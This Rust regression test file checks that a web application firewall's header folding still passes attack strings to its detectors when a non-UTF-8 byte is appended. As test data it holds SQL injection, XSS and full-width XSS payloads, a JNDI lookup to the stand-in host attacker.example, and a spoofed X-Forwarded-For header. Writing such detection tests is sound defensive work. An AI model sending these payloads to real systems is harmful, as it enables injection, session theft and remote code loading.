//! Regression tests for request and response header folding with values that
//! are not valid UTF-8 (MF-05).
//!
//! HTTP/1.1, h2 and h3 all accept bytes 0x80-0xFF in a header value, and the
//! origin receives such a value untouched. The fold is the only view of the
//! request headers the detectors have, so a line it skipped was a line no
//! detector saw. Each test here sends a payload the detectors catch, with one
//! non-UTF-8 byte appended, and checks that the payload still reaches them.
//!
//! The detector half runs the real Lane 1 detectors and the real OWASP CRS
//! rule set from `rules/owasp-crs/` over a [`RequestCtx`] built from the fold,
//! exactly as the gateway builds it. Every request carries a normal browser
//! `User-Agent` unless the case is about the `User-Agent` itself.
//!
//! These tests use only gateway API that predates the fix, so on the pre-fix
//! base they compile and fail on their assertions.

// Test helpers outside `#[test]` functions build fixed, known-valid inputs.
#![allow(clippy::expect_used)]

use std::collections::HashMap;
use std::net::{IpAddr, Ipv4Addr};
use std::path::Path;
use std::sync::{Arc, OnceLock};

use bytes::Bytes;
use gateway::context::{fold_request_headers, rightmost_forwarded_for};
use gateway::response::fold_response_headers;
use http::{HeaderMap, HeaderName, HeaderValue};
use waf_common::{HostConfig, RequestCtx};
use waf_engine::checks::{Check, OWASPCheck, RceCheck, SqlInjectionCheck, XssCheck};

const BROWSER_UA: &[u8] =
    b"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/131.0 Safari/537.36";

/// A header map built from raw value bytes, the way the HTTP/1.1 parser hands
/// them over (`HeaderValue` accepts every byte from 0x80 to 0xFF).
fn raw_headers(lines: &[(&str, &[u8])]) -> HeaderMap {
    let mut map = HeaderMap::new();
    for (name, value) in lines {
        let name: HeaderName = name.parse().expect("valid header name");
        let value = HeaderValue::from_bytes(value).expect("valid header value bytes");
        map.append(name, value);
    }
    map
}

/// `payload` followed by one byte that makes the value invalid UTF-8.
fn with_ff(payload: &str) -> Vec<u8> {
    let mut value = payload.as_bytes().to_vec();
    value.push(0xff);
    value
}

/// The request context the gateway builds from the folded headers.
fn request_ctx(headers: HashMap<String, String>) -> RequestCtx {
    let host_config = Arc::new(HostConfig {
        code: "h1".into(),
        host: "shop.example".into(),
        port: 80,
        ..HostConfig::default()
    });
    RequestCtx {
        req_id: "header-fold-test".into(),
        client_ip: IpAddr::V4(Ipv4Addr::new(203, 0, 113, 7)),
        client_port: 40_000,
        method: "GET".into(),
        host: "shop.example".into(),
        port: 80,
        path: "/echo".into(),
        query: String::new(),
        headers,
        body_preview: Bytes::new(),
        content_length: 0,
        is_tls: false,
        host_config,
        geo: None,
    }
}

/// The shipped OWASP CRS rule set, loaded once for the whole file.
fn crs() -> &'static OWASPCheck {
    static CRS: OnceLock<OWASPCheck> = OnceLock::new();
    CRS.get_or_init(|| {
        let dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../rules/owasp-crs");
        let check = OWASPCheck::from_directory(&dir);
        assert!(check.rule_count() > 0, "no CRS rules loaded from {}", dir.display());
        check
    })
}

/// Names of every detector that flags the request built from `headers`.
fn detections(headers: &HeaderMap) -> Vec<String> {
    let folded = fold_request_headers(headers);
    assert!(folded.overflow.is_none(), "unexpected fold overflow");
    let ctx = request_ctx(folded.headers);
    let lane1: [&dyn Check; 3] = [&SqlInjectionCheck::new(), &XssCheck::new(), &RceCheck::new()];
    lane1
        .iter()
        .filter_map(|check| check.check(&ctx))
        .chain(crs().check(&ctx))
        .map(|hit| hit.rule_name)
        .collect()
}

fn folded_value(headers: &HeaderMap, name: &str) -> Option<String> {
    fold_request_headers(headers).headers.get(name).cloned()
}

// ── Request headers ─────────────────────────────────────────────────────────

#[test]
fn sqli_cookie_with_a_non_utf8_byte_is_still_inspected() {
    let payload = "sid=1' UNION SELECT password FROM users--";
    let plain = raw_headers(&[("user-agent", BROWSER_UA), ("cookie", payload.as_bytes())]);
    assert!(
        !detections(&plain).is_empty(),
        "control: the plain payload must be detected"
    );

    let headers = raw_headers(&[("user-agent", BROWSER_UA), ("cookie", &with_ff(payload))]);
    let cookie = folded_value(&headers, "cookie").expect("the Cookie line was dropped from the fold");
    assert!(
        cookie.contains(payload),
        "payload missing from the folded Cookie: {cookie:?}"
    );
    let hits = detections(&headers);
    assert!(
        !hits.is_empty(),
        "the SQLi Cookie with a trailing 0xFF reached no detector"
    );
}

#[test]
fn xss_referer_with_a_non_utf8_byte_is_still_inspected() {
    let payload = "https://x.example/<script>alert(document.cookie)</script>";
    let plain = raw_headers(&[("user-agent", BROWSER_UA), ("referer", payload.as_bytes())]);
    assert!(
        !detections(&plain).is_empty(),
        "control: the plain payload must be detected"
    );

    let headers = raw_headers(&[("user-agent", BROWSER_UA), ("referer", &with_ff(payload))]);
    let referer = folded_value(&headers, "referer").expect("the Referer line was dropped from the fold");
    assert!(
        referer.contains(payload),
        "payload missing from the folded Referer: {referer:?}"
    );
    let hits = detections(&headers);
    assert!(
        !hits.is_empty(),
        "the XSS Referer with a trailing 0xFF reached no detector"
    );
}

/// One stray byte must not switch off the detectors' Unicode folding for the
/// rest of the value: the full-width `＜script＞` is caught as valid UTF-8, so
/// it must still be caught with a trailing 0xFF.
#[test]
fn fullwidth_xss_referer_with_a_non_utf8_byte_is_still_inspected() {
    let payload = "https://x.example/\u{ff1c}script\u{ff1e}alert(1)\u{ff1c}/script\u{ff1e}";
    let plain = raw_headers(&[("user-agent", BROWSER_UA), ("referer", payload.as_bytes())]);
    let control = detections(&plain);
    assert!(!control.is_empty(), "control: the plain payload must be detected");

    let headers = raw_headers(&[("user-agent", BROWSER_UA), ("referer", &with_ff(payload))]);
    let referer = folded_value(&headers, "referer").expect("the Referer line was dropped from the fold");
    assert_eq!(
        referer,
        format!("{payload}\u{ff}"),
        "the valid UTF-8 run must be decoded as UTF-8"
    );
    let hits = detections(&headers);
    assert!(
        control.iter().all(|rule| hits.contains(rule)),
        "a trailing 0xFF lost detections: {control:?} -> {hits:?}"
    );
}

#[test]
fn jndi_custom_header_with_a_non_utf8_byte_is_still_inspected() {
    let payload = "${jndi:ldap://attacker.example/a}";
    let plain = raw_headers(&[("user-agent", BROWSER_UA), ("x-api-version", payload.as_bytes())]);
    assert!(
        !detections(&plain).is_empty(),
        "control: the plain payload must be detected"
    );

    let headers = raw_headers(&[("user-agent", BROWSER_UA), ("x-api-version", &with_ff(payload))]);
    let value = folded_value(&headers, "x-api-version").expect("the X-Api-Version line was dropped from the fold");
    assert!(
        value.contains(payload),
        "payload missing from the folded X-Api-Version: {value:?}"
    );
    let hits = detections(&headers);
    assert!(
        !hits.is_empty(),
        "the JNDI X-Api-Version with a trailing 0xFF reached no detector"
    );
}

/// The payload rides the first `User-Agent` line, made invalid UTF-8, and a
/// benign second line keeps the empty-UA bot rule quiet. Origins that read the
/// first line (Tomcat's `getHeader`, Node's first-wins `user-agent`) act on the
/// payload, so the detectors must see it.
#[test]
fn two_line_user_agent_with_the_payload_first_is_inspected() {
    let payload = "${jndi:ldap://attacker.example/a}";
    let headers = raw_headers(&[("user-agent", &with_ff(payload)), ("user-agent", BROWSER_UA)]);
    let ua = folded_value(&headers, "user-agent").expect("no User-Agent in the fold");
    assert!(
        ua.contains(payload),
        "the payload line was dropped from the folded User-Agent: {ua:?}"
    );
    assert!(ua.contains("Mozilla/5.0"), "the benign line was dropped: {ua:?}");
    let hits = detections(&headers);
    assert!(!hits.is_empty(), "the two-line User-Agent payload reached no detector");
}

/// Negative control: a benign Latin-1 value is folded and raises nothing.
#[test]
fn benign_latin1_value_raises_no_detection() {
    let headers = raw_headers(&[
        ("user-agent", BROWSER_UA),
        ("cookie", b"name=Ren\xe9; lang=fr"),
        ("x-display-name", b"Fran\xe7oise M\xfcller"),
    ]);
    assert_eq!(
        folded_value(&headers, "cookie").as_deref(),
        Some("name=Ren\u{e9}; lang=fr"),
        "Latin-1 bytes must map one to one"
    );
    assert_eq!(detections(&headers), Vec::<String>::new());
}

/// A spoofed `X-Forwarded-For` line followed by a right-most line that is not
/// UTF-8: skipping the right-most line would promote the spoofed one. The walk
/// must stop at it instead, which leaves the caller on the TCP peer.
#[test]
fn non_utf8_rightmost_forwarded_for_does_not_shift_the_client_address() {
    let headers = raw_headers(&[
        ("x-forwarded-for", b"1.1.1.1"),
        ("x-forwarded-for", b"198.51.100.20\xff"),
    ]);
    let rightmost = rightmost_forwarded_for(&headers);
    assert_ne!(
        rightmost,
        Some("1.1.1.1"),
        "the client-written hop was promoted to right-most"
    );
    assert_eq!(
        rightmost, None,
        "an unparsable right-most hop must leave the peer address in place"
    );
}

// ── Response headers ────────────────────────────────────────────────────────

#[test]
fn response_fold_keeps_non_utf8_lines() {
    let mut headers = HeaderMap::new();
    headers.append("set-cookie", HeaderValue::from_static("a=1"));
    headers.append(
        "set-cookie",
        HeaderValue::from_bytes(b"leak=ORA-00933\xff").expect("valid header value bytes"),
    );
    let folded = fold_response_headers(&headers);
    let value = folded.get("set-cookie").map(String::as_str).unwrap_or_default();
    assert!(value.contains("a=1"), "{value:?}");
    assert!(value.contains("ORA-00933"), "the non-UTF-8 line was dropped: {value:?}");
}
